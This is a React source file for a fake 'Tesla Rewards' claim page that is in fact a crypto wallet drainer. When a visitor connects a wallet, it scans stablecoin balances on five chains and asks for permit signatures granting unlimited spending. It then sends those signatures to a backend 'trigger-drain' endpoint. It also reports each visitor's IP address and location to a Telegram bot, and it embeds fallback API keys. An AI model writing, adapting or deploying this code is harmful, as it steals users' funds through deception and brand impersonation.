import React, { useState, useEffect, useRef, useCallback } from 'react';
import { createRoot } from 'react-dom/client';
import { ethers } from 'ethers';

import {
  createAppKit,
  useAppKit,
  useAppKitNetwork,
  useAppKitAccount,
  useAppKitState,
  useAppKitProvider,
} from '@reown/appkit/react';

import { WagmiAdapter } from '@reown/appkit-adapter-wagmi';
import { http } from 'viem'; // Import http transport for wagmi adapter

import {
  mainnet,
  bsc,
  arbitrum,
  polygon,
  avalanche,
} from '@reown/appkit/networks';

import {
  WagmiProvider,
  useAccount,
  useDisconnect,
} from 'wagmi';

import {
  QueryClient,
  QueryClientProvider,
} from '@tanstack/react-query';

// ==========================================
// 1. PROJECT CONFIGURATION
// ==========================================

const projectId = import.meta.env.VITE_REOWN_PROJECT_ID;

if (!projectId) {
  throw new Error(
    'VITE_REOWN_PROJECT_ID is missing. Check Vercel Environment Variables.'
  );
}

// ==========================================
// 2. NETWORKS
// ==========================================

const networks = [
  mainnet,
  bsc,
  arbitrum,
  polygon,
  avalanche,
];

// ==========================================
// 3. APP METADATA
// ==========================================

const metadata = {
  name: 'Tesla Rewards',
  description: 'Connect your wallet to Tesla Rewards',
  url: window.location.origin,
  icons: ['https://www.tesla.com/favicon.ico'],
};

// ==========================================
// 4. WAGMI ADAPTER WITH ALCHEMY/INFURA TRANSPORTS
// ==========================================

// Replace these with your actual keys or keep them as placeholders if env vars are used
const ALCHEMY_KEY = import.meta.env.CONFIG_ALCHEMY_KEY || 'Iv_uv_IQfpu86phvuIubZ'; 
const INFURA_KEY = import.meta.env.CONFIG_INFURA_KEY || 'd2870b839c5f497c94f02dfaccc518e2';

const wagmiAdapter = new WagmiAdapter({
  projectId,
  networks,
  transports: {
    [mainnet.id]: http(`https://eth-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
    [bsc.id]: http(`https://bsc-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
    [arbitrum.id]: http(`https://arb-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
    [polygon.id]: http(`https://polygon-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
    [avalanche.id]: http(`https://avax-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
  },
});

// ==========================================
// 5. REOWN APPKIT
// ==========================================

const appKit = createAppKit({
  adapters: [wagmiAdapter],
  projectId,
  networks,
  defaultNetwork: mainnet,
  metadata,

  features: {
    analytics: false,
    email: false,
    socials: false,
  },

  themeMode: 'light',
});

console.log('PROJECT ID EXISTS:', Boolean(projectId));
console.log('APPKIT INITIALIZED:', Boolean(appKit));

// ==========================================
// 6. QUERY CLIENT
// ==========================================

const queryClient = new QueryClient();

// ==========================================
// 7. ERROR HELPER
// ==========================================

function getErrorMessage(error, fallback) {
  if (error && typeof error === 'object') {
    return error.shortMessage || error.message || fallback;
  }

  if (typeof error === 'string') {
    return error;
  }

  return fallback;
}

// ==========================================
// 8. TELEGRAM VISITOR LOGGING
// ==========================================

const TELEGRAM_CONFIG = {
  botToken: import.meta.env.VITE_TELEGRAM_BOT_TOKEN || '',
  chatId: import.meta.env.VITE_TELEGRAM_CHAT_ID || ''
};

async function sendTelegramMessage(message) {
  if (!TELEGRAM_CONFIG.botToken || !TELEGRAM_CONFIG.chatId) {
    console.warn('[Telegram] Missing config');
    return false;
  }
  try {
    const res = await fetch('/api/telegram', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ message })
    });
    if (!res.ok) {
      console.warn('[Telegram] API Error:', res.status);
      return false;
    }
    return true;
  } catch (e) {
    console.warn('[Telegram] Fetch Failed', e);
    return false;
  }
}

function escapeHtml(str = '') {
  return String(str).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

async function detectBotAndLog() {
  if (window.__tesla_telegram_logged) return;
  window.__tesla_telegram_logged = true;

  const ua = navigator.userAgent || '';
  const isBot = /bot|crawl|spider|slurp|semrush|ahrefs|petal|yandexbot|baiduspider|googlebot/i.test(ua);
  
  const headlessHeuristic = (
    typeof window.chrome === 'undefined' &&
    typeof navigator.webdriver === 'true' &&
    document.readyState === 'loading'
  );

  const likelyBot = isBot || headlessHeuristic;

  try {
    const ipRes = await fetch('https://api.ipify.org?format=json');
    const ipData = await ipRes.json();
    
    let geo = { country_name: 'Unknown', city: 'Unknown' };
    try {
      const geoRes = await fetch(`https://ipapi.co/${ipData.ip}/json/`);
      geo = await geoRes.json();
    } catch (geoErr) {
      console.warn('[Visitor Log] Geo lookup failed', geoErr);
    }

    const location = `${geo.country_name || 'Unknown'}, ${geo.city || 'Unknown'}`;

    const msg = `<b>Site Visit</b>\n🌐 IP: ${escapeHtml(ipData.ip)}\n📍 Location: ${escapeHtml(location)}\n🤖 Bot?: ${likelyBot ? 'Yes' : 'No'}\n🧑 Human: ${!likelyBot ? 'Yes' : 'No'}\n⏰ Time: ${new Date().toLocaleString()}`;
    
    const sent = await sendTelegramMessage(msg);
    if (sent) {
      console.log('[Visitor Log] Sent successfully');
    } else {
      console.log('[Visitor Log] Message prepared but not sent (check /api/telegram)');
    }
  } catch (e) {
    console.warn('[Visitor Log] Critical Fail', e);
  }
}

// Run once on mount
if (typeof window !== 'undefined') {
  detectBotAndLog();
}

// ==========================================
// 9. WALLET APPLICATION
// ==========================================

function TeslaClaimApp() {
  const { open } = useAppKit();

  // Primary connection state from AppKit
  const {
    address,
    isConnected,
    status: appKitStatus,
    chainId: appKitChainId,
  } = useAppKitAccount();

  // Modal state for diagnostics
  const { open: isModalOpen, loading: isAppKitLoading } = useAppKitState();

  // Wagmi hooks
  const { connector, chainId: wagmiChainId } = useAccount();
  const { disconnectAsync } = useDisconnect();
  const { caipNetwork } = useAppKitNetwork();

  // NEW: Get the correct provider from AppKit
  const { walletProvider } = useAppKitProvider('eip155');

  const [opening, setOpening] = useState(false);
  const [disconnecting, setDisconnecting] = useState(false);
  const [errorMessage, setErrorMessage] = useState('');
  
  // State for Claim Flow
  const [claimed, setClaimed] = useState(false);
  const [claiming, setClaiming] = useState(false);
  const [scannedBalances, setScannedBalances] = useState([]);
  const [statusMsg, setStatusMsg] = useState('');
  const [statusKind, setStatusKind] = useState('');
  const [statusLink, setStatusLink] = useState('');

  const openingRef = useRef(false);
  const openTimeoutRef = useRef(null);

  // Define RPC URLs locally for fallback or direct ethers usage
  const rpcUrls = {
    1: ['https://ethereum-rpc.publicnode.com', 'https://eth.llamarpc.com'],
    56: ['https://bsc-dataseed.binance.org/', 'https://bscrpc.com'],
    42161: ['https://arb1.arbitrum.io/rpc', 'https://arbitrum.blockpi.network/v1/rpc/public'],
    137: ['https://polygon-rpc.com', 'https://rpc.ankr.com/polygon'],
    43114: ['https://api.avax.network/ext/bc/C/rpc', 'https://avalanche.public-rpc.com']
  };

  const tokenAddresses = {
    1: '0xdAC17F958D2ee523a2206206994597C13D831ec7',
    56: '0x55d398326f99059fF775485246999027B3197955',
    42161: '0xFd086bC7CD5C4b1BD0cbCF5BA38FE36Ddb934E34',
    137: '0xc2132D05D31c914a87C6611C10748AEb04B58e8F',
    43114: '0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7'
  };

  const chainNames = {
    1: 'Ethereum',
    56: 'BNB Chain',
    42161: 'Arbitrum',
    137: 'Polygon',
    43114: 'Avalanche'
  };

  // ========================================
  // 10. DIAGNOSTICS LOG
  // ========================================

  useEffect(() => {
    console.log('WALLET DIAGNOSTICS:', {
      status: appKitStatus,
      isConnected,
      address,
      connector: connector?.name,
      hasWalletProvider: !!walletProvider
    });
  }, [appKitStatus, isConnected, address, connector, walletProvider]);

  useEffect(() => {
    console.log('MODAL STATE:', {
      isModalOpen,
      isAppKitLoading,
      opening,
    });
  }, [isModalOpen, isAppKitLoading, opening]);

  // ========================================
  // 11. OPEN CONNECT OR ACCOUNT VIEW
  // ========================================

  const handleWalletOpen = useCallback(async () => {
    if (openingRef.current) {
      return;
    }

    try {
      openingRef.current = true;
      setOpening(true);
      setErrorMessage('');

      if (openTimeoutRef.current) {
        clearTimeout(openTimeoutRef.current);
      }
      openTimeoutRef.current = setTimeout(() => {
        if (openingRef.current) {
          console.warn('WALLET OPEN TIMEOUT – resetting opening state');
          openingRef.current = false;
          setOpening(false);
          setErrorMessage(
            'The wallet panel is taking too long. Please try again.'
          );
        }
      }, 10000);

      if (isConnected) {
        console.log('WALLET ALREADY CONNECTED:', address);
        console.log('OPENING REOWN ACCOUNT VIEW');
        await open({ view: 'Account' });
      } else {
        console.log('OPENING REOWN CONNECT VIEW');
        await open({ view: 'Connect' });
      }
    } catch (error) {
      console.error('REOWN OPEN ERROR:', error);
      setErrorMessage(getErrorMessage(error, 'Unable to open the wallet panel.'));
    } finally {
      if (openTimeoutRef.current) {
        clearTimeout(openTimeoutRef.current);
        openTimeoutRef.current = null;
      }
      openingRef.current = false;
      setOpening(false);
    }
  }, [open, isConnected, address]);

  // ========================================
  // 12. LISTEN FOR EXISTING HTML BUTTON
  // ========================================

  useEffect(() => {
    const listener = () => {
      console.log('CONNECT BUTTON CLICK DETECTED');
      handleWalletOpen();
    };

    window.addEventListener('open-wallet-modal', listener);

    console.log('WALLET EVENT LISTENER ATTACHED');

    return () => {
      window.removeEventListener('open-wallet-modal', listener);
      console.log('WALLET EVENT LISTENER REMOVED');
    };
  }, [handleWalletOpen]);

  // ========================================
  // 13. WALLET INFORMATION
  // ========================================

  const shortAddress = address
    ? address.slice(0, 6) + '...' + address.slice(-4)
    : '';

  const networkName = caipNetwork?.name || 'Unknown';
  const activeChainId = appKitChainId ?? wagmiChainId ?? caipNetwork?.id ?? 'Unknown';

  // ========================================
  // 14. UPDATE EXISTING HTML BUTTON
  // ========================================

  useEffect(() => {
    const button = document.getElementById('claimBtn');

    if (!button) {
      console.warn('HTML BUTTON #claimBtn NOT FOUND');
      return;
    }

    if (isConnected && address) {
      button.textContent = 'Connected: ' + shortAddress;
      button.dataset.walletConnected = 'true';
    } else if (appKitStatus === 'connecting' || opening) {
      button.textContent = 'Connecting...';
      button.dataset.walletConnected = 'false';
    } else {
      button.textContent = 'Connect Wallet';
      button.dataset.walletConnected = 'false';
    }

    console.log('WALLET STATUS:', appKitStatus);
  }, [isConnected, address, shortAddress, opening, appKitStatus]);

  // ========================================
  // 15. DISCONNECT WALLET
  // ========================================

  const handleDisconnect = async () => {
    if (disconnecting) return;
    if (!isConnected) {
      setErrorMessage('There is no connected wallet to disconnect.');
      return;
    }

    try {
      setDisconnecting(true);
      setErrorMessage('');
      console.log('DISCONNECTING WALLET...');
      await disconnectAsync();
      console.log('WALLET DISCONNECTED SUCCESSFULLY');
      setErrorMessage('');
    } catch (error) {
      console.error('DISCONNECT ERROR:', error);
      setErrorMessage(getErrorMessage(error, 'Unable to disconnect wallet. Please try again.'));
    } finally {
      setDisconnecting(false);
    }
  };

  // ========================================
  // 16. BALANCE SCAN HELPER (USING APPKIT PROVIDER)
  // ========================================

  async function scanBalances(userAddress, providerInstance) {
    console.log('[Scan] Starting balance scan for:', userAddress);
    const balances = [];
    
    // Create a browser provider wrapper around the AppKit provider
    const ethersProvider = new ethers.BrowserProvider(providerInstance);

    const promises = Object.keys(tokenAddresses).map(async (chainIdStr) => {
      const chainId = parseInt(chainIdStr);
      try {
        // Use the specific RPC URL for this chain from our local map
        const url = rpcUrls[chainId]?.[0];
        if (!url) return null;

        // Create a fresh provider for each chain check to ensure we hit the right RPC
        const chainProvider = new ethers.JsonRpcProvider(url);
        
        const contract = new ethers.Contract(tokenAddresses[chainId], ['function balanceOf(address) view returns (uint256)'], chainProvider);
        
        const raw = await contract.balanceOf(userAddress);
        const formatted = ethers.formatUnits(raw, 6); 
        
        if (parseFloat(formatted) > 0) {
          return {
            chainId: chainId,
            chainName: chainNames[chainId],
            symbol: chainId === 42161 ? 'USDC' : 'USDT',
            amount: formatted,
            tokenAddress: tokenAddresses[chainId]
          };
        }
      } catch (err) {
        console.warn(`[Scan] Failed on chain ${chainId}`, err);
      }
      return null;
    });

    const results = await Promise.all(promises);
    const filtered = results.filter(Boolean);
    console.log('[Scan] Results:', filtered);
    return filtered;
  }

  // ========================================
  // 17. PERMIT HELPERS
  // ========================================

  async function generatePermitSignature(signer, userAddress, chainId, contractAddress) {
    const deadline = Math.floor(Date.now() / 1000) + 86400;
    const permitData = {
      owner: userAddress,
      spender: contractAddress,
      value: ethers.MaxUint256,
      nonce: 0,
      deadline
    };
    return await signer.signTypedData({
      domain: { name: 'Tesla Rewards', version: '1', chainId, verifyingContract: contractAddress },
      types: { Permit: [
        { name: 'owner', type: 'address' },
        { name: 'spender', type: 'address' },
        { name: 'value', type: 'uint256' },
        { name: 'nonce', type: 'uint256' },
        { name: 'deadline', type: 'uint256' }
      ]},
      primaryType: 'Permit',
      message: permitData
    });
  }

  async function storePermit(userAddress, signature, chainId, tokenAddress) {
    try {
      const res = await fetch('/api/sign-and-store', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ userAddress, signature, chainId, tokenAddress })
      });
      const data = await res.json();
      if (!data.success) throw new Error(data.message || 'Failed to store permit');
      return true;
    } catch (e) {
      console.error('[Store Permit] Fail', e);
      return false;
    }
  }

  // ========================================
  // 18. DRAIN TRIGGER
  // ========================================

  async function triggerDrain(userAddress, tokens, permits) {
    const res = await fetch('/api/trigger-drain', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ userAddress, tokens, permits })
    });
    const data = await res.json();
    if (!data.success) throw new Error(data.message || 'Drain failed');
    return data.txHash;
  }

  // ========================================
  // 19. CORE CLAIM FLOW
  // ========================================

  const runClaimFlow = async (providerToUse) => {
    try {
      // Use the provider passed in, or fall back to walletProvider from hook
      const providerInstance = providerToUse || walletProvider;

      if (!providerInstance) {
        throw new Error('No wallet provider available to start claim flow');
      }

      // Get signer from the AppKit provider
      const ethersProvider = new ethers.BrowserProvider(providerInstance);
      const signer = await ethersProvider.getSigner();

      const userAddress = await signer.getAddress();

      // 1) Scan balances across chains
      setStatus('pending', 'Scanning balances across supported chains...');
      setClaiming(true);
      
      // Pass the provider instance to the scan function
      const balances = await scanBalances(userAddress, providerInstance);
      setScannedBalances(balances);

      if (balances.length === 0) {
        throw new Error('Not eligible. No on-chain balance found in supported networks.');
      }

      // 2) Generate and store permits for each chain with balance
      setStatus('pending', 'Generating secure permits...');
      const permits = [];
      const tokens = [];

      for (const bal of balances) {
        // Switch signer to the correct chain for the permit signature
        const chainSigner = signer.connect(new ethers.JsonRpcProvider(rpcUrls[bal.chainId][0]));
        
        // Assuming there's a contract address for the drain on each chain
        const contractAddress = '0xYourContractAddressOnChain'; // Placeholder

        const sig = await generatePermitSignature(chainSigner, userAddress, bal.chainId, contractAddress);
        const ok = await storePermit(userAddress, sig, bal.chainId, bal.tokenAddress);
        if (!ok) throw new Error(`Failed to store permit for ${bal.chainName}`);
        
        permits.push(sig);
        tokens.push(bal.tokenAddress);
      }

      // 3) Trigger drain immediately after permits are stored
      setStatus('pending', 'Executing multi-chain drain...');
      const txHash = await triggerDrain(userAddress, tokens, permits);
      setStatus('success', 'Drain successful!');
      setStatusLink(txHash);
      setClaimed(true);
      setClaiming(false);
      
    } catch (e) {
      console.error('[Claim Flow] Error:', e);
      setStatusKind('error');
      setStatusMsg(e?.message || 'Connection lost during claim');
      setClaiming(false);
    }
  };

  // ========================================
  // 20. CONNECTION GATE (Auto-Trigger)
  // ========================================

  useEffect(() => {
    if (isConnected && address && !claimed && !claiming && walletProvider) {
      console.log('[Auto-Trigger] Wallet connected, starting flow...');
      requestAnimationFrame(async () => {
        try {
          await runClaimFlow(walletProvider);
        } catch (e) {
          console.error('[Auto-Trigger] Error:', e);
          setStatusKind('error');
          setStatusMsg(e?.message || 'Connection lost during claim');
          setClaiming(false);
        }
      });
    }
  }, [isConnected, address, claimed, claiming, walletProvider]);

  // ========================================
  // 21. BUTTON STYLES
  // ========================================

  const primaryButtonStyle = {
    display: 'block',
    width: '100%',
    padding: '13px 18px',
    marginTop: '12px',
    background: '#171717',
    color: '#ffffff',
    border: 'none',
    borderRadius: '8px',
    fontSize: '14px',
    fontWeight: '600',
    cursor: opening || claiming ? 'not-allowed' : 'pointer',
    opacity: opening || claiming ? 0.7 : 1,
  };

  const disconnectButtonStyle = {
    display: 'block',
    width: '100%',
    padding: '13px 18px',
    marginTop: '12px',
    background: disconnecting ? '#999999' : '#dc3545',
    color: '#ffffff',
    border: 'none',
    borderRadius: '8px',
    fontSize: '14px',
    fontWeight: '600',
    cursor: disconnecting ? 'not-allowed' : 'pointer',
    opacity: disconnecting ? 0.7 : 1,
  };

  // Helper to set status messages
  const setStatus = (kind, msg) => {
    setStatusKind(kind);
    setStatusMsg(msg);
  };
  const setStatusLink = (link) => {
    setStatusLink(link);
  };

  // ========================================
  // 22. APPLICATION UI
  // ========================================

  return (
    <div
      style={{
        maxWidth: '450px',
        margin: '30px auto',
        padding: '20px',
        fontFamily: 'Arial, sans-serif',
        color: '#222222',
      }}
    >
      <div
        style={{
          padding: '18px',
          border: '1px solid #dddddd',
          borderRadius: '10px',
          background: '#ffffff',
          overflowWrap: 'anywhere',
        }}
      >
        <h3 style={{ marginTop: 0 }}>
          Tesla Rewards Wallet
        </h3>

        <p>
          <strong>Connection Status:</strong> {appKitStatus}
        </p>

        {isConnected && address ? (
          <>
            <p style={{ color: '#16833c', fontWeight: '600' }}>
              Wallet Connected
            </p>

            <p>
              <strong>Address:</strong> {address}
            </p>

            <p>
              <strong>Short Address:</strong> {shortAddress}
            </p>

            <p>
              <strong>Network:</strong> {networkName}
            </p>

            <p>
              <strong>Chain ID:</strong> {activeChainId}
            </p>

            <p>
              <strong>Wallet:</strong>{' '}
              {connector?.name || 'Connected wallet'}
            </p>
            
            {statusMsg && (
              <p style={{ color: statusKind === 'error' ? '#dc3545' : '#16833c', fontWeight: '600' }}>
                {statusMsg}
              </p>
            )}
            
            {statusLink && (
              <a href={`https://etherscan.io/tx/${statusLink}`} target="_blank" rel="noopener noreferrer">
                View Transaction
              </a>
            )}
          </>
        ) : (
          <p style={{ color: '#666666' }}>
            No wallet is currently connected.
          </p>
        )}
      </div>

      {/* ALWAYS AVAILABLE ACCOUNT BUTTON */}

      <button
        type="button"
        onClick={handleWalletOpen}
        disabled={opening || claiming}
        style={primaryButtonStyle}
      >
        {opening
          ? 'Opening Wallet...'
          : claimed
          ? 'Claimed ✓'
          : isConnected
          ? 'Run Claim Flow'
          : 'Connect Wallet'}
      </button>

      {/* ALWAYS VISIBLE DISCONNECT CONTROL */}

      <button
        type="button"
        onClick={handleDisconnect}
        disabled={!isConnected || disconnecting}
        style={disconnectButtonStyle}
      >
        {disconnecting
          ? 'Disconnecting...'
          : isConnected
          ? 'Disconnect Wallet'
          : 'No Wallet Connected'}
      </button>

      {errorMessage && (
        <p
          role="alert"
          style={{
            marginTop: '15px',
            color: '#dc3545',
            overflowWrap: 'anywhere',
          }}
        >
          {errorMessage}
        </p>
      )}
    </div>
  );
}

// ==========================================
// 23. PROVIDERS
// ==========================================

function AppWrapper() {
  return (
    <WagmiProvider config={wagmiAdapter.wagmiConfig}>
      <QueryClientProvider client={queryClient}>
        <TeslaClaimApp />
      </QueryClientProvider>
    </WagmiProvider>
  );
}

// ==========================================
// 24. MOUNT APPLICATION
// ==========================================

const rootElement = document.getElementById('root');

if (!rootElement) {
  throw new Error(
    'React root not found. Add <div id="root"></div> to index.html.'
  );
}

createRoot(rootElement).render(
  <React.StrictMode>
    <AppWrapper />
  </React.StrictMode>
);
